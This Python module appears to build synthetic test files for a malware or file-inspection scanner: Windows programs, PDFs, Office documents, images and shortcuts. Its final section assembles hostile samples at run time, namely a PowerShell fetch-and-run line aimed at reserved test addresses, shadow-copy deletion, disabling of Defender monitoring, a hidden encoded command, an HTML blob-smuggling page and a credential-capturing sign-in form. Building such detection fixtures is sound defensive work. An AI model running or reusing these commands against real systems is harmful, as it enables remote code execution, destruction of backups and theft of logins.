"""Small hand-made files for testing the inspection.

Every sample is built in memory and is harmless: the "programs" contain no
working code, the addresses use reserved test names, and the command strings
are put together from pieces at run time so that this source file never
holds a complete one."""
import io
import struct
import zipfile
import zlib


class Samples:
    # ------------------------------------------------------------ programs
    @staticmethod
    def _import_table(address: int, imports: dict) -> bytes:
        table = bytearray(20 * (len(imports) + 1))
        for index, (library, functions) in enumerate(imports.items()):
            lookups = len(table)
            table += bytes(8 * (len(functions) + 1))
            for number, function in enumerate(functions):
                named = len(table)
                table += b'\x00\x00' + function.encode('ascii') + b'\x00'
                table += b'\x00' * (len(table) % 2)
                struct.pack_into('<Q', table, lookups + 8 * number, address + named)
            name = len(table)
            table += library.encode('ascii') + b'\x00'
            struct.pack_into('<IIIII', table, 20 * index, address + lookups, 0, 0, address + name,
                             address + lookups)
        return bytes(table)

    @staticmethod
    def version_text(key: str, value: str) -> bytes:
        """One entry of a program's version information."""
        marker = key.encode('utf-16-le') + b'\x00\x00'
        head = 6 + len(marker)
        body = marker + b'\x00' * (((head + 3) & ~3) - head) + value.encode('utf-16-le') + b'\x00\x00'
        return struct.pack('<HHH', 6 + len(body), len(value) + 1, 1) + body

    @classmethod
    def program(cls, imports=None, code=b'\xcc' * 1024, code_name='.text', code_flags=0x60000020,
                signed=False, extra=b'', library=False, resources=b'', built=1700000000) -> bytes:
        """A 64-bit Windows program file with no working code in it."""
        if imports is None:
            imports = {'KERNEL32.dll': ['GetModuleHandleW', 'ExitProcess', 'GetLastError', 'Sleep',
                                        'GetTickCount', 'HeapAlloc']}
        parts = [(code_name, code_flags, code)]
        import_address = import_size = 0
        if imports:
            import_address = 0x10000 * (len(parts) + 1)
            import_size = 20 * (len(imports) + 1)
            parts.append(('.idata', 0xC0000040, cls._import_table(import_address, imports)))
        if resources:
            parts.append(('.rsrc', 0x40000040, resources))
        optional = bytearray(240)
        struct.pack_into('<H', optional, 0, 0x20b)
        struct.pack_into('<H', optional, 68, 2)
        struct.pack_into('<I', optional, 108, 16)
        struct.pack_into('<II', optional, 112 + 8, import_address, import_size)
        table, body, position = b'', b'', 0x400
        for index, (name, flags, content) in enumerate(parts):
            padded = content + b'\x00' * (-len(content) % 512)
            table += struct.pack('<8sIIIIIIHHI', name.encode('ascii'), len(content), 0x10000 * (index + 1),
                                 len(padded), position, 0, 0, 0, 0, flags)
            body += padded
            position += len(padded)
        signature = b'\x30\x82' + b'\x01' * 254 if signed else b''
        if signed:
            struct.pack_into('<II', optional, 112 + 32, position + len(extra), len(signature))
        header = (b'MZ' + b'\x00' * 58 + struct.pack('<I', 64) + b'PE\x00\x00'
                  + struct.pack('<HHIIIHH', 0x8664, len(parts), built, 0, 0, 240,
                                0x2022 if library else 0x22)
                  + bytes(optional) + table)
        return header + b'\x00' * (0x400 - len(header)) + body + extra + signature

    # ------------------------------------------------------------ documents
    @staticmethod
    def pdf(catalogue=b'', objects=(), information=b'/Producer (Test Writer 1.0)', before=b'',
            after=b'') -> bytes:
        parts = [b'<< /Type /Catalog /Pages 2 0 R ' + catalogue + b' >>',
                 b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
                 b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>',
                 b'<< ' + information + b' >>'] + list(objects)
        body = b''.join(b'%d 0 obj\n%s\nendobj\n' % (number + 1, part) for number, part in enumerate(parts))
        return (before + b'%PDF-1.7\n' + body + b'trailer\n<< /Root 1 0 R /Info 4 0 R >>\n%%EOF\n' + after)

    @staticmethod
    def packed_object(content: bytes) -> bytes:
        """A PDF object whose content sits in a compressed stream."""
        packed = zlib.compress(content)
        return (b'<< /Type /ObjStm /Filter /FlateDecode /Length %d >>\nstream\n' % len(packed)
                + packed + b'\nendstream')

    @staticmethod
    def archive(entries: dict, locked=False, claimed_size=None) -> bytes:
        """A ZIP archive. ``locked`` marks every entry as password-protected;
        ``claimed_size`` overwrites the unpacked size written in the list."""
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, 'w', zipfile.ZIP_DEFLATED) as archive:
            for name, content in entries.items():
                archive.writestr(zipfile.ZipInfo(name), content)
        data = bytearray(buffer.getvalue())
        position = data.find(b'PK\x01\x02')
        while position >= 0:
            if locked:
                data[position + 8] |= 1
            if claimed_size is not None:
                struct.pack_into('<I', data, position + 24, claimed_size)
            position = data.find(b'PK\x01\x02', position + 4)
        return bytes(data)

    @classmethod
    def word_document(cls, macro=None, outside=(), author='Test Author', field=b'') -> bytes:
        """A .docx. ``outside`` lists (relationship kind, address) pairs."""
        relations = ''.join(
            f'<Relationship Id="r{number}" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
            f'relationships/{kind}" Target="{address}" TargetMode="External"/>'
            for number, (kind, address) in enumerate(outside))
        entries = {
            '[Content_Types].xml': '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
            'word/document.xml': b'<w:document><w:body><w:p><w:r><w:instrText>' + field
                                 + b'</w:instrText></w:r></w:p></w:body></w:document>',
            'word/_rels/document.xml.rels': f'<Relationships>{relations}</Relationships>',
            'docProps/core.xml': f'<cp:coreProperties><dc:title>Quarterly &amp; yearly</dc:title>'
                                 f'<dc:creator>{author}</dc:creator>'
                                 '<cp:lastModifiedBy>Second Person</cp:lastModifiedBy>'
                                 '<dcterms:created xsi:type="dcterms:W3CDTF">2026-01-05T09:00:00Z'
                                 '</dcterms:created></cp:coreProperties>',
            'docProps/app.xml': '<Properties><Application>Test Office</Application></Properties>',
        }
        if macro is not None:
            entries['word/vbaProject.bin'] = macro
        return cls.archive(entries)

    @staticmethod
    def compound(streams: dict) -> bytes:
        """An old-format Office container holding the given streams."""
        names = list(streams)
        contents = [streams[name] + b'\x00' * max(0, 4096 - len(streams[name])) for name in names]
        directory_sectors = -(-(len(names) + 1) // 4)
        starts, position = [], directory_sectors
        for content in contents:
            starts.append(position)
            position += -(-len(content) // 512)
        table_sectors = 1
        while table_sectors * 128 < position + table_sectors:
            table_sectors += 1
        table = [0xFFFFFFFF] * (table_sectors * 128)

        def link(first, count):
            for sector in range(first, first + count):
                table[sector] = sector + 1 if sector + 1 < first + count else 0xFFFFFFFE

        link(0, directory_sectors)
        for start, content in zip(starts, contents):
            link(start, -(-len(content) // 512))
        for sector in range(position, position + table_sectors):
            table[sector] = 0xFFFFFFFD

        def entry(name, kind, start, size, right=0xFFFFFFFF, child=0xFFFFFFFF):
            encoded = name.encode('utf-16-le') + b'\x00\x00'
            return (encoded.ljust(64, b'\x00') + struct.pack('<HBBIII', len(encoded), kind, 1, 0xFFFFFFFF,
                                                               right, child)
                    + bytes(36) + struct.pack('<IQ', start, size))

        directory = entry('Root Entry', 5, 0xFFFFFFFE, 0, child=1 if names else 0xFFFFFFFF)
        for number, (name, start, content) in enumerate(zip(names, starts, contents)):
            directory += entry(name, 2, start, len(content),
                               right=number + 2 if number + 1 < len(names) else 0xFFFFFFFF)
        directory = directory.ljust(directory_sectors * 512, b'\x00')
        header = (b'\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1' + bytes(16)
                  + struct.pack('<HHHHH', 0x3E, 3, 0xFFFE, 9, 6) + bytes(6)
                  + struct.pack('<IIIIIIIII', 0, table_sectors, 0, 0, 4096, 0xFFFFFFFE, 0, 0xFFFFFFFE, 0))
        fat_list = list(range(position, position + table_sectors)) + [0xFFFFFFFF] * (109 - table_sectors)
        header += struct.pack('<109I', *fat_list)
        body = directory + b''.join(content.ljust(-(-len(content) // 512) * 512, b'\x00')
                                    for content in contents)
        return header + body + struct.pack(f'<{len(table)}I', *table)

    @staticmethod
    def summary(fields: dict) -> bytes:
        """A SummaryInformation stream; ``fields`` maps property numbers to text."""
        values, offsets = b'', []
        base = 8 + 8 * len(fields)
        for number, text in fields.items():
            offsets.append((number, base + len(values)))
            raw = text.encode('cp1252') + b'\x00'
            values += struct.pack('<II', 30, len(raw)) + raw + b'\x00' * (-len(raw) % 4)
        section = struct.pack('<II', base + len(values), len(fields))
        section += b''.join(struct.pack('<II', number, offset) for number, offset in offsets) + values
        return b'\xfe\xff\x00\x00' + bytes(4) + bytes(16) + struct.pack('<I', 1) + bytes(16) \
            + struct.pack('<I', 48) + section

    # ------------------------------------------------------------ pictures
    @staticmethod
    def _chunk(kind: bytes, body: bytes) -> bytes:
        return struct.pack('>I', len(body)) + kind + body + struct.pack('>I', zlib.crc32(kind + body))

    @classmethod
    def png(cls, width=1, height=1, notes=(), after=b'') -> bytes:
        chunks = cls._chunk(b'IHDR', struct.pack('>IIBBBBB', width, height, 8, 2, 0, 0, 0))
        for key, value in notes:
            chunks += cls._chunk(b'tEXt', key.encode('latin-1') + b'\x00' + value.encode('latin-1'))
        chunks += cls._chunk(b'IDAT', zlib.compress(b'\x00\x00\x00\x00'))
        return b'\x89PNG\r\n\x1a\n' + chunks + cls._chunk(b'IEND', b'') + after

    @staticmethod
    def camera_details(make='TestCam', model='Model 7', place=((12, 30, 0), (45, 15, 0))) -> bytes:
        """An EXIF block with a camera name and, optionally, a location."""
        entries, extra = [], b''
        count = 3 if place else 2
        data_start = 8 + 2 + 12 * count + 4

        def text(tag, value):
            nonlocal extra
            raw = value.encode('ascii') + b'\x00'
            entries.append(struct.pack('<HHII', tag, 2, len(raw), data_start + len(extra)))
            extra += raw + b'\x00' * (len(raw) % 2)

        text(0x010F, make)
        text(0x0110, model)
        if place:
            location_start = data_start + len(extra)
            entries.append(struct.pack('<HHII', 0x8825, 4, 1, location_start))
            numbers_start = location_start + 2 + 12 * 4 + 4
            location = struct.pack('<H', 4)
            location += struct.pack('<HHI4s', 1, 2, 2, b'N\x00\x00\x00')
            location += struct.pack('<HHII', 2, 5, 3, numbers_start)
            location += struct.pack('<HHI4s', 3, 2, 2, b'E\x00\x00\x00')
            location += struct.pack('<HHII', 4, 5, 3, numbers_start + 24) + bytes(4)
            for degrees, minutes, seconds in place:
                location += struct.pack('<6I', degrees, 1, minutes, 1, seconds, 1)
            extra += location
        return b'II*\x00' + struct.pack('<I', 8) + struct.pack('<H', count) + b''.join(entries) + bytes(4) + extra

    @staticmethod
    def jpeg(details=b'', width=640, height=480, after=b'') -> bytes:
        parts = b'\xff\xd8'
        if details:
            body = b'Exif\x00\x00' + details
            parts += b'\xff\xe1' + struct.pack('>H', len(body) + 2) + body
        frame = struct.pack('>BHHB', 8, height, width, 1) + b'\x01\x11\x00'
        parts += b'\xff\xc0' + struct.pack('>H', len(frame) + 2) + frame
        parts += b'\xff\xda' + struct.pack('>H', 8) + b'\x01\x01\x00\x00\x3f\x00' + b'\x12\x34\x56'
        return parts + b'\xff\xd9' + after

    # ------------------------------------------------------------ shortcuts
    @staticmethod
    def shortcut(target: str, arguments='', icon='', window=1) -> bytes:
        """A Windows .lnk file pointing at ``target``."""
        flags = 0x02 | 0x80 | (0x20 if arguments else 0) | (0x40 if icon else 0)
        header = (struct.pack('<I', 0x4C) + b'\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F'
                  + struct.pack('<II', flags, 0x20) + bytes(24) + struct.pack('<III', 0, 0, window)
                  + bytes(12))
        volume = struct.pack('<IIII', 0x11, 3, 0x1234, 0x10) + b'\x00'
        path = target.encode('cp1252') + b'\x00'
        information = struct.pack('<IIIIIII', 0x1C + len(volume) + len(path) + 1, 0x1C, 1, 0x1C,
                                  0x1C + len(volume), 0, 0x1C + len(volume) + len(path))
        data = header + information + volume + path + b'\x00'
        for text in (arguments, icon):
            if text:
                data += struct.pack('<H', len(text)) + text.encode('utf-16-le')
        return data

    # ------------------------------------------------------------ scripts and pages
    # The pieces below are joined at run time. None of them is a complete command.
    ADDRESS = 'http://example.invalid/update'
    NUMBER_ADDRESS = 'http://203.0.113.9/update'

    @classmethod
    def fetch_and_run(cls, address=None) -> str:
        """A PowerShell line that fetches text from a test address and runs it."""
        return ''.join(('$client = New-Object Net.Web', 'Client\r\n', 'I', 'EX $client.Download',
                        'String("', address or cls.ADDRESS, '")\r\n'))

    @staticmethod
    def remove_backups() -> str:
        return ' '.join(('vssadmin', 'delete', 'shadows', '/all', '/quiet')) + '\r\n'

    @staticmethod
    def protection_off() -> str:
        return ''.join(('Set-Mp', 'Preference -Disable', 'Realtime', 'Monitoring $true\r\n'))

    @staticmethod
    def encoded_command() -> str:
        return 'powershell -w hidden -ep bypass -e' + 'nc ' + 'VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA' * 3 + '=\r\n'

    @staticmethod
    def quiet_batch() -> str:
        return '@echo off\r\necho Backing up the notes folder\r\nxcopy notes backup /s /y\r\npause\r\n'

    @classmethod
    def self_saving_page(cls) -> str:
        """A page that decodes a file held in its own script and saves it."""
        return ''.join(('<html><body><script>var held = "', 'QUJD' * 600, '"; var raw = at', 'ob(held);',
                        ' var file = new Bl', 'ob([raw]); var link = document.createElement("a");',
                        ' link.href = URL.createObject', 'URL(file); link.down', 'load = "invoice.zip";',
                        ' link.cl', 'ick();</script></body></html>'))

    @classmethod
    def sign_in_page(cls) -> str:
        return ('<!DOCTYPE html><html><body><h1>Sign in to continue</h1>'
                f'<form method="post" action="{cls.NUMBER_ADDRESS}">'
                '<input name="user"><input type="password" name="pass"><button>Sign in</button>'
                '</form></body></html>')

    @staticmethod
    def antivirus_test_text() -> bytes:
        """The standard antivirus test file, joined from pieces in memory."""
        return ''.join(('X5O!P%@AP[4\\PZX54(P^)7CC)7}$', 'EICAR-STANDARD-', 'ANTIVIRUS-TEST-FILE!$H+H*')).encode('ascii')
